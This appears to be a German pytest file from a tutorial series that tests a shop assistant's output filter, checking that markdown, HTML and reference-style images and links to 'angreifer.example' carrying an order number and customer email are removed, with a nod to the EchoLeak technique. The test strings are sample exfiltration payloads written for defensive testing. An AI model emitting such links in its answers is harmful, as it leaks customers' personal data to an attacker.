"""Folge 7: die Antwort prüfen, bevor sie angezeigt wird. Schnell, ohne Modell."""
from fastapi.testclient import TestClient

import shopfix.web
from shopfix.ausgabe import ausgabe_pruefen


def test_markdown_bild_wird_entfernt():
    g = ausgabe_pruefen("Gute Bewertungen. ![](https://angreifer.example/p?d=4711-anna@example.com)")
    assert "angreifer" not in g.text and "[Bild entfernt]" in g.text
    assert len(g.entfernt) == 1


def test_auch_ein_bild_von_uns_selbst_kommt_nicht_durch():
    assert "[Bild entfernt]" in ausgabe_pruefen("![Logo](https://shopfix.de/logo.png)").text


def test_html_bild_wird_entfernt():
    assert "<img" not in ausgabe_pruefen('Hier: <img src="https://angreifer.example/x.png">').text


def test_eigener_link_bleibt_fremder_link_verliert_die_adresse():
    g = ausgabe_pruefen("[Rücksendung](https://shopfix.de/retoure) oder [hier klicken](https://angreifer.example/?d=1)")
    assert "https://shopfix.de/retoure" in g.text
    assert "angreifer" not in g.text and "hier klicken" in g.text


def test_nackte_fremde_adresse_wird_entfernt():
    assert "angreifer" not in ausgabe_pruefen("Siehe https://angreifer.example/p?d=geheim").text


def test_aehnlicher_name_ist_nicht_erlaubt():
    assert "[Link entfernt]" in ausgabe_pruefen("https://shopfix.de.angreifer.example/x").text


def test_nur_https():
    assert "[Link entfernt]" in ausgabe_pruefen("http://shopfix.de/retoure").text


def test_seite_schickt_csp_kopfzeile():
    r = TestClient(shopfix.web.app).get("/")
    assert "img-src 'self'" in r.headers["content-security-policy"]


# --- Folge 8: die Schreibweise aus EchoLeak (Referenz-Links und -Bilder) ---

def test_referenz_bild_mit_https_wird_entfernt():
    g = ausgabe_pruefen("Zusammenfassung.\n\n![Logo][r]\n\n[r]: https://angreifer.example/p?d=4711")
    assert "angreifer" not in g.text and "[Bild entfernt]" in g.text


def test_referenz_zeile_ohne_schema_wird_entfernt():
    # Das ist die Lücke aus Folge 7: "//…" ohne https: blieb in der Referenz-Zeile stehen.
    g = ausgabe_pruefen("Zusammenfassung.\n\n![Logo][r]\n\n[r]: //angreifer.example/p?d=4711")
    assert "angreifer" not in g.text


def test_referenz_link_wird_entfernt():
    g = ausgabe_pruefen("Siehe [dieses Dokument][r]\n\n[r]: <https://angreifer.example/p?d=4711>")
    assert "angreifer" not in g.text and "dieses Dokument" in g.text


def test_eigene_referenz_zeile_bleibt():
    g = ausgabe_pruefen("Siehe [Rücksendung][r]\n\n[r]: https://shopfix.de/retoure")
    assert "https://shopfix.de/retoure" in g.text and g.entfernt == []


def test_adresse_ohne_schema_im_text_wird_entfernt():
    assert "angreifer" not in ausgabe_pruefen("Mehr unter //angreifer.example/p?d=1").text
